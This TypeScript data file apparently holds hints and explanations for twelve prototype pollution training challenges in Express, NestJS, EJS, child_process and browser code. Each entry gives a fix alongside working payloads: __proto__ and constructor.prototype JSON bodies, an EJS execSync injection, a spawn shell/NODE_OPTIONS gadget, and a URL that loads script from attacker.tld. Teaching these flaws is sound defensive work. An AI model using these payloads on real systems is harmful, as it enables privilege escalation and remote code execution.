import type { SnippetEnMap } from '../snippetEn'

const map: SnippetEnMap = {
  'js-proto-deepmerge-01': {
    title: 'Node.js (Express): Recursive settings merge via deepMerge (__proto__)',
    hints: [
      'JSON.parse in express.json() creates the "__proto__" key as an own property of the object.',
      'What does target["__proto__"] return when walking Object.keys(source) recursively?',
      'target["__proto__"] points to Object.prototype, and deepMerge pollutes the prototype of every object in the process.',
    ],
    explanation: {
      rootCause:
        'JSON.parse creates "__proto__" as an own enumerable property of req.body. Accessing target["__proto__"] returns Object.prototype, and deepMerge writes properties into it.',
      exploitation:
        'Sending {"__proto__": {"isAdmin": true}} pollutes Object.prototype.isAdmin for the entire Node.js process.',
      fixNotes:
        'Ignore the __proto__, constructor and prototype keys when walking the input object (and use Object.hasOwn when reading/writing).',
      interviewChecklist: [
        'Explain why JSON.parse creates "__proto__" as an own property',
        'Demonstrate Object.prototype pollution through target["__proto__"]',
        'Block __proto__, constructor, prototype',
      ],
    },
  },
  'js-proto-constructor-bypass-02': {
    title:
      'Node.js (Express): Bypassing the __proto__ filter via the constructor.prototype chain',
    hints: [
      'A key === "__proto__" filter is already in place. How else can you reach Object.prototype in JS?',
      'For any object, target["constructor"] is Object, and target["constructor"]["prototype"] is Object.prototype.',
      'The payload {"constructor": {"prototype": {"isAdmin": true}}} bypasses this filter.',
    ],
    explanation: {
      rootCause:
        'Blocking only the __proto__ key does not protect against the target["constructor"]["prototype"] chain, which leads to the same Object.prototype.',
      exploitation:
        'Passing {"constructor": {"prototype": {"isAdmin": true}}} bypasses if (key === "__proto__") and pollutes Object.prototype.',
      fixNotes:
        'Block all three keys (__proto__, constructor, prototype) and, where possible, create the target object via Object.create(null).',
      interviewChecklist: [
        'Show the __proto__ filter bypass via constructor.prototype',
        'Add constructor and prototype to the list of forbidden keys',
      ],
    },
  },
  'ts-proto-setbypath-03': {
    title:
      'TypeScript (Express): Writing through a nested string path in setByPath',
    hints: [
      'What happens when path = "__proto__.polluted" or "constructor.prototype.polluted" is passed?',
      'The loop descends the prototype chain current = current[part] without checking the segment name.',
      'You need to block the __proto__, constructor, prototype segments and check Object.hasOwn.',
    ],
    explanation: {
      rootCause:
        'The setByPath function does not check path segments for __proto__, constructor and prototype while navigating current = current[part].',
      exploitation:
        'A request {"path": "__proto__.isAdmin", "value": true} writes isAdmin = true into Object.prototype.',
      fixNotes:
        'Check each path segment against ["__proto__", "constructor", "prototype"] and use Object.hasOwn(current, part).',
      interviewChecklist: [
        'Point out path = "__proto__.x" / "constructor.prototype.x"',
        'Forbid dangerous path segments and use Object.hasOwn',
      ],
    },
  },
  'js-proto-query-parser-04': {
    title:
      'Node.js (Express): Custom query-string parser with square brackets',
    hints: [
      'What does match return for the string ?__proto__[role]=superadmin?',
      'root = "__proto__", nested = "role". result["__proto__"] resolves to Object.prototype!',
      'Use URLSearchParams, qs with allowPrototypes: false, and/or Object.create(null).',
    ],
    explanation: {
      rootCause:
        'A custom query-string parser writes nested keys into a plain {} object without filtering __proto__, constructor and prototype.',
      exploitation:
        'The query string ?__proto__[role]=superadmin sets Object.prototype.role = "superadmin".',
      fixNotes:
        'Use the built-in URLSearchParams or the qs library with allowPrototypes: false, and create the root container via Object.create(null).',
      interviewChecklist: [
        'Show the ?__proto__[role]=superadmin exploit',
        'Suggest URLSearchParams / qs (allowPrototypes: false) / Object.create(null)',
      ],
    },
  },
  'ts-proto-gadget-auth-05': {
    title:
      'TypeScript (Express): Authorization bypass when reading a missing property (Gadget)',
    hints: [
      'In loadSessionUser the user object has no own isAdmin property.',
      'Where will the JS engine look for user.isAdmin if it is not on the user object itself?',
      'Along the prototype chain (Object.prototype.isAdmin)! Use Object.hasOwn(user, "isAdmin") && user.isAdmin === true.',
    ],
    explanation: {
      rootCause:
        'The user object has no own isAdmin field, so with Prototype Pollution present anywhere else in the application, user.isAdmin is read from Object.prototype.',
      exploitation:
        'After Object.prototype.isAdmin = true is polluted via another endpoint, any authenticated user passes the requireAdmin middleware.',
      fixNotes:
        'In addition to eliminating the prototype pollution source, check critical flags via Object.hasOwn(user, "isAdmin") && user.isAdmin === true (and explicitly default isAdmin: false).',
      interviewChecklist: [
        'Understand the Prototype Pollution Gadget concept when reading optional fields',
        'Suggest Object.hasOwn(...) and explicit isAdmin: false initialization',
      ],
    },
  },
  'js-proto-gadget-spawn-06': {
    title:
      'Node.js (child_process.spawn): Escalating Prototype Pollution to RCE via process options',
    hints: [
      'The call spawn("convert", [...], { stdio: "ignore" }) looks safe. How could Prototype Pollution help here?',
      'spawn reads the shell, env, argv0 and cwd properties from the options object without checking Object.hasOwn!',
      'Polluting Object.prototype.shell = "/bin/sh" and Object.prototype.env turns this call into RCE.',
    ],
    explanation: {
      rootCause:
        'In Node.js, child_process.spawn reads the shell, env, cwd options without checking the object\'s own properties. The passed options object { stdio: "ignore" } inherits from Object.prototype.',
      exploitation:
        'With Prototype Pollution, an attacker sets Object.prototype.shell = "/bin/sh" and Object.prototype.env = { NODE_OPTIONS: "--require /tmp/pwn.js" }, achieving RCE when spawn is called.',
      fixNotes:
        'Pass spawn an options object with no prototype (Object.create(null)) with shell: false explicitly set.',
      interviewChecklist: [
        'Know the classic Node.js RCE gadget via spawn options (shell/env) under Prototype Pollution',
        'Use Object.create(null) + shell: false',
      ],
    },
  },
  'js-proto-gadget-ejs-07': {
    title:
      'Node.js (EJS): Code execution through inherited template engine options',
    hints: [
      'The template is static and <%= name %> is escaped. Where does RCE come from under Prototype Pollution?',
      'Older EJS versions read the outputFunctionName and escapeFunction properties from the options object { cache: false }.',
      'If they are absent from the options object, they are taken from Object.prototype and interpolated into the generated template JS function!',
    ],
    explanation: {
      rootCause:
        'Older EJS versions read the outputFunctionName / escapeFunction options from the settings object without a hasOwnProperty check, allowing JS code to be injected into the compiled template via Prototype Pollution.',
      exploitation:
        'Polluting Object.prototype.outputFunctionName = "x;process.mainModule.require(\'child_process\').execSync(\'id\');s" triggers RCE when any EJS template is rendered.',
      fixNotes:
        'Upgrade EJS to current versions, eliminate the Prototype Pollution source, and pass options based on Object.create(null).',
      interviewChecklist: [
        'Know the EJS gadget (outputFunctionName / escapeFunction) under Prototype Pollution',
        'Upgrade EJS and pass options via Object.create(null)',
      ],
    },
  },
  'js-proto-json-merge-patch-08': {
    title:
      'Node.js (JSON Merge Patch RFC 7396): Applying a patch to service configuration',
    hints: [
      'The standard RFC 7396 algorithm iterates Object.keys(patch).',
      'If the patch contains the "__proto__" or "constructor" key, it is not filtered out.',
      'Passing {"__proto__": {"polluted": true}} modifies Object.prototype.',
    ],
    explanation: {
      rootCause:
        'An RFC 7396 implementation copies all keys from the parsed JSON patch without filtering __proto__, constructor and prototype.',
      exploitation:
        'Sending a JSON Merge Patch with a "__proto__" key and a nested object pollutes the global Object.prototype.',
      fixNotes:
        'Explicitly filter out __proto__, constructor and prototype in the patch application loop.',
      interviewChecklist: [
        'Find the unprotected Object.keys(patch) loop in RFC 7396',
        'Add a forbidden-key check for __proto__, constructor, prototype',
      ],
    },
  },
  'ts-proto-nestjs-mergedeep-09': {
    title:
      'TypeScript (NestJS): Passing an unvalidated @Body() into recursive mergeDeep',
    hints: [
      'Why does NestJS ValidationPipe not filter out extra fields in @Body() here?',
      'The parameter type payload is declared as Record<string, any> instead of a strict DTO class with class-validator decorators.',
      'And inside mergeDeep there is no protection against __proto__, constructor and prototype.',
    ],
    explanation: {
      rootCause:
        'Using Record<string, any> in @Body() disables NestJS ValidationPipe whitelist filtering, and the mergeDeep function does not block __proto__, constructor and prototype.',
      exploitation:
        'Sending PATCH /api/v1/account/ui with {"__proto__": {"polluted": true}} pollutes Object.prototype on the server.',
      fixNotes:
        'Describe input with strict DTO classes, enable ValidationPipe({ whitelist: true, forbidNonWhitelisted: true }), and filter dangerous keys in mergeDeep.',
      interviewChecklist: [
        'Note Record<string, any> (ValidationPipe bypass) + unsafe mergeDeep',
        'Suggest a strict DTO + whitelist ValidationPipe + key filtering',
      ],
    },
  },
  'ts-proto-dom-xss-10': {
    title:
      'TypeScript (Browser DOM): Client-side Prototype Pollution into DOM XSS via URL parameters',
    hints: [
      'Look at getQueryObject() and where widgetConfig.cdnHost comes from.',
      'The link ?__proto__[cdnHost]=https://attacker.tld writes cdnHost into Object.prototype.',
      'Since widgetConfig has no own cdnHost property, a script from attacker.tld is loaded (Client-side Prototype Pollution -> DOM XSS).',
    ],
    explanation: {
      rootCause:
        'The getQueryObject() URL parameter parser allows polluting Object.prototype.cdnHost via ?__proto__[cdnHost]=..., which is used as a gadget when building script.src.',
      exploitation:
        'Navigating to ?__proto__[cdnHost]=https://attacker.tld loads a malicious tracker.js from the attacker\'s domain (DOM XSS).',
      fixNotes:
        'Use URLSearchParams, create the resulting object via Object.create(null), and filter dangerous keys.',
      interviewChecklist: [
        'Link Client-side Prototype Pollution in getQueryObject() to the script.src gadget',
        'Suggest URLSearchParams / Object.create(null) and key filtering',
      ],
    },
  },
  'ts-proto-gadget-search-options-11': {
    title:
      'TypeScript (Node.js): How Prototype Pollution affects optional fields in request settings',
    hints: [
      'The includeHidden property is not set in the object options = { limit: 25 }.',
      'With Prototype Pollution present in another module of the application, Object.prototype.includeHidden = true will affect this function.',
      'Initialize includeHidden: false explicitly or check Object.hasOwn(options, "includeHidden").',
    ],
    explanation: {
      rootCause:
        'Checking the optional options.includeHidden property without explicit initialization or Object.hasOwn reads the value from Object.prototype when it is polluted anywhere else in the process.',
      exploitation:
        'After Object.prototype.includeHidden = true is polluted, every user starts seeing hidden/deleted listings.',
      fixNotes:
        'Explicitly initialize boolean flags (includeHidden: false), use Object.create(null) for options, or check Object.hasOwn.',
      interviewChecklist: [
        'Understand how Node.js\'s single-threaded event loop makes Prototype Pollution global',
        'Explicitly set default properties or check Object.hasOwn',
      ],
    },
  },
  'js-proto-for-in-clone-12': {
    title:
      'Node.js: Cloning an object via for ... in when handling metadata',
    hints: [
      'Why is the loop for (const key in input) dangerous when cloning a JSON object?',
      'for...in iterates properties along the prototype chain and also captures the own "__proto__" key from JSON.parse.',
      'Use Object.keys(input) with explicit skipping of __proto__, constructor and prototype.',
    ],
    explanation: {
      rootCause:
        'The for...in loop iterates enumerable properties along the prototype chain and captures the own "__proto__" key from JSON.parse, allowing the prototype to be modified or Prototype Pollution to occur during merging.',
      exploitation:
        'Passing {"__proto__": {"polluted": true}} into userMeta during copying/further merging pollutes the prototype.',
      fixNotes:
        'For copying user structures use Object.keys(input) (or structuredClone) with explicit skipping of __proto__, constructor and prototype.',
      interviewChecklist: [
        'Point out the risks of for...in (prototype iteration + __proto__)',
        'Replace with Object.keys(input) + __proto__, constructor, prototype filtering',
      ],
    },
  },
}

export default map